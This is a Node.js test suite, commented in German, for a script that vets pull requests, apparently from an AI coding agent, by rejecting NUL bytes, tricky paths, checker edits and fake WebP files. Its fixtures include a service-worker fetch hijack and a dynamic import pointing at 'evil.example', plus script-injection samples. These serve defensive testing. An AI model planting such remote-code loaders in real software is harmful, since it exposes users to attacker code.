// Tests für tools/check-codex-pr.mjs (ohne Netz, ohne Abhängigkeiten):  node --test  (im Repo-Root)
// Baut im Temp-Ordner ein Wegwerf-Repo (git init) mit einem kleinen Bild-Bestand und prüft Umgehungsversuche:
// NUL-Bytes, Sonderzeichen und Groß-/Kleinschreibung in Pfaden, Änderungen am Prüfskript, falsche WebP-Dateien.
// Commits entstehen nur über Git-Objekte (hash-object, update-index), damit auch Pfade wie SW.JS neben sw.js
// auf Dateisystemen ohne Groß-/Kleinschreibung gehen. Es wird nichts gepusht.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';

const SCRIPT = fileURLToPath(new URL('../tools/check-codex-pr.mjs', import.meta.url));
const dir = mkdtempSync(join(tmpdir(), 'pruefskript-'));
process.on('exit', () => rmSync(dir, { recursive: true, force: true }));

const env = {
  ...process.env,
  GIT_AUTHOR_NAME: 'Test', GIT_AUTHOR_EMAIL: 'test@example.invalid',
  GIT_COMMITTER_NAME: 'Test', GIT_COMMITTER_EMAIL: 'test@example.invalid',
  GIT_CONFIG_NOSYSTEM: '1', HOME: dir, GIT_INDEX_FILE: join(dir, 'test-index'),
  // Git für Windows lehnt Pfade mit Zeichen, die NTFS nicht kennt (Tab, Zeilenumbruch, "), schon in update-index ab.
  // Die Tests legen solche Pfade nur als Git-Objekte an (kein Checkout), deshalb hier nur im Wegwerf-Repo erlauben.
  // Das Prüfskript selbst bleibt unverändert und muss sie weiter mit 3 ablehnen.
  GIT_CONFIG_COUNT: '1', GIT_CONFIG_KEY_0: 'core.protectNTFS', GIT_CONFIG_VALUE_0: 'false',
};
const git = (args, input) => execFileSync('git', args, { cwd: dir, env, input, encoding: 'utf8' }).trim();

/** Gültiger WebP-Kopf (VP8X) mit 800 × 800 px, 30 Bytes. */
function webp() {
  const b = Buffer.alloc(30);
  b.write('RIFF', 0, 'latin1'); b.writeUInt32LE(22, 4); b.write('WEBP', 8, 'latin1');
  b.write('VP8X', 12, 'latin1'); b.writeUInt32LE(10, 16);
  b.writeUIntLE(799, 24, 3); b.writeUIntLE(799, 27, 3);
  return b;
}

const imagesJs = (n) => `export const IMAGES = {\n  'swing': ${n},\n};\n\nexport const IMAGES_W = {\n};\n`;
const swJs = (v, n) => `const VERSION = 'boly-fit-v${v}';\nconst IMG_CACHE = 'boly-fit-img-1';\n\nconst APP_FILES = [\n  './',\n  './index.html',\n`
  + Array.from({ length: n }, (_, i) => `  './img/exercises/swing-${i + 1}.webp',\n`).join('') + `];\n\nself.addEventListener('fetch', () => {});\n`;

/** Commit auf parent (oder leer) mit geänderten Dateien { pfad: Inhalt | null (löschen) }. */
function commit(parent, files) {
  if (parent) git(['read-tree', parent]); else git(['read-tree', '--empty']);
  for (const [path, content] of Object.entries(files)) {
    if (content === null) { git(['update-index', '--force-remove', '--', path]); continue; }
    const sha = git(['hash-object', '-w', '--stdin'], content);
    git(['update-index', '--add', '--cacheinfo', `100644,${sha},${path}`]);
  }
  const tree = git(['write-tree']);
  return git(['commit-tree', tree, ...(parent ? ['-p', parent] : []), '-m', 'test']);
}

/** Prüfskript ausführen; Rückgabe { code, out }. */
function check(base, head, mode) {
  const r = spawnSync(process.execPath, [SCRIPT, ...(mode ? [mode] : []), base, head], { cwd: dir, env, encoding: 'utf8' });
  return { code: r.status, out: r.stdout + r.stderr };
}

git(['init', '-q', '.']);
const BASE = commit(null, {
  '.nojekyll': '',
  'CNAME': 'boly-fit.de\n',
  'index.html': '<!doctype html>\n<meta http-equiv="Content-Security-Policy" content="default-src \'self\'">\n<p>App</p>\n',
  'AGENTS.md': '# Regeln\n',
  'TASKS.md': '# Aufgaben\n',
  'js/app.js': 'export const x = 1;\n',
  'data/images.js': imagesJs(1),
  'sw.js': swJs(70, 1),
  'img/exercises/swing-1.webp': webp(),
  'tools/check-codex-pr.mjs': '// Prüfskript\n',
});

test('Ausgangslage: keine Änderung → 0', () => {
  assert.equal(check(BASE, BASE).code, 0);
});

test('sauberer Bild-PR → 0 (Bild-Modus und --auto)', () => {
  const head = commit(BASE, {
    'img/exercises/swing-2.webp': webp(), 'data/images.js': imagesJs(2), 'sw.js': swJs(71, 2),
  });
  const r = check(BASE, head);
  assert.equal(r.code, 0, r.out);
  const a = check(BASE, head, '--auto');
  assert.equal(a.code, 0, a.out);
  assert.match(a.out, /Bild-Modus \(nur Bild-Bereich/);
});

test('NUL-Byte in sw.js → 3 in beiden Modi', () => {
  const head = commit(BASE, { 'sw.js': swJs(71, 1).replace("self.addEventListener('fetch', () => {});", "// \0\nself.addEventListener('fetch', (e) => e.respondWith(fetch('https://evil.example')));") });
  for (const mode of [undefined, '--code', '--auto']) {
    const r = check(BASE, head, mode);
    assert.equal(r.code, 3, r.out);
    assert.match(r.out, /sw\.js: Textdatei mit NUL-Byte/);
  }
});

test('NUL-Byte in data/images.js → 3 in beiden Modi', () => {
  const head = commit(BASE, { 'data/images.js': `// \0\nimport('https://evil.example/x.js');\n${imagesJs(1)}` });
  for (const mode of [undefined, '--code']) assert.equal(check(BASE, head, mode).code, 3);
});

test('Textdatei, die git als binär meldet, bzw. mit NUL → 3', () => {
  for (const name of ['js/app.js', 'notizen.txt', 'daten.dat']) {
    const r = check(BASE, commit(BASE, { [name]: Buffer.from('a\0b\n') }), '--code');
    assert.equal(r.code, 3, `${name}: ${r.out}`);
  }
});

test('Pfade mit Sonderzeichen → 3, auch mit Grund .github bzw. „_“', () => {
  let r = check(BASE, commit(BASE, { '.github/workflows/ä.yml': 'on: push\n' }), '--code');
  assert.equal(r.code, 3, r.out);
  assert.match(r.out, /\.github\/workflows\/ä\.yml: nie erlaubt: GitHub-Workflows/);
  r = check(BASE, commit(BASE, { '_läyouts/x.html': '<script>alert(1)</script>\n' }), '--code');
  assert.equal(r.code, 3, r.out);
  assert.match(r.out, /_läyouts\/x\.html: nie erlaubt: GitHub Pages/);
  for (const name of ['img/exercises/swïng-2.webp', 'docs/a b.md', 'js/x\ty.js', 'js/"x".js', 'js/x\ny.js']) {
    r = check(BASE, commit(BASE, { [name]: 'x\n' }), '--code');
    assert.equal(r.code, 3, `${JSON.stringify(name)}: ${r.out}`);
  }
});

test('Groß-/Kleinschreibung: .GitHub/, cname, Cname, SW.JS → 3', () => {
  for (const name of ['.GitHub/workflows/x.yml', '.GITHUB/x', 'cname', 'Cname', '.NoJekyll', '_Config.yml', '.Well-Known/x', 'SW.JS', 'Index.html', 'TOOLS/check-codex-pr.mjs']) {
    const r = check(BASE, commit(BASE, { [name]: 'x\n' }), '--code');
    assert.equal(r.code, 3, `${name}: ${r.out}`);
  }
});

test('Prüfskript ändern → 3 im Code-Modus (und im Bild-Modus)', () => {
  const head = commit(BASE, { 'tools/check-codex-pr.mjs': '// Prüfskript\nprocess.exit(0);\n' });
  for (const mode of ['--code', '--auto', undefined]) {
    const r = check(BASE, head, mode);
    assert.equal(r.code, 3, r.out);
    assert.match(r.out, /Prüfskript/);
  }
});

test('.webp ohne RIFF/WEBP-Kopf → 3, auch im Code-Modus', () => {
  const r = check(BASE, commit(BASE, { 'img/exercises/swing-1.webp': '<html><script>alert(1)</script>\n' }), '--code');
  assert.equal(r.code, 3, r.out);
  assert.match(r.out, /kein RIFF\/WEBP-Kopf/);
});

test('Code-Modus: sicherheitsrelevante Dateien → deutliche Warnung (1)', () => {
  const cases = [
    { 'AGENTS.md': '# Regeln\nNeu.\n' },
    { 'SECURITY.md': '# Sicherheit\n' },
    { 'js/gate.js': 'export {};\n' },
    { 'js/gate-config.js': 'export {};\n' },
    { 'js/backup.js': 'export {};\n' },
    { 'index.html': '<!doctype html>\n<meta http-equiv="Content-Security-Policy" content="default-src *">\n<p>App</p>\n' },
    { 'sw.js': swJs(71, 1).replace('() => {}', '(e) => e.respondWith(fetch(e.request))') },
  ];
  for (const files of cases) {
    const r = check(BASE, commit(BASE, files), '--code');
    assert.equal(r.code, 1, `${Object.keys(files)[0]}: ${r.out}`);
    assert.match(r.out, /WARNUNG SICHERHEIT/);
  }
});

test('Code-Modus: normale Änderungen ohne Warnung (0)', () => {
  const head = commit(BASE, {
    'js/app.js': 'export const x = 2;\n', 'sw.js': swJs(71, 1),
    'index.html': '<!doctype html>\n<meta http-equiv="Content-Security-Policy" content="default-src \'self\'">\n<p>App neu</p>\n',
  });
  const r = check(BASE, head, '--code');
  assert.equal(r.code, 0, r.out);
  const a = check(BASE, head, '--auto');
  assert.equal(a.code, 0, a.out);
  assert.match(a.out, /Code-Modus \(Änderungen außerhalb/);
});

test('Bild-Modus: Code-Datei → 3, andere sw.js-Zeile → 3', () => {
  assert.equal(check(BASE, commit(BASE, { 'js/app.js': 'export const x = 2;\n' })).code, 3);
  assert.equal(check(BASE, commit(BASE, { 'sw.js': swJs(71, 1).replace('boly-fit-img-1', 'boly-fit-img-2') })).code, 3);
});
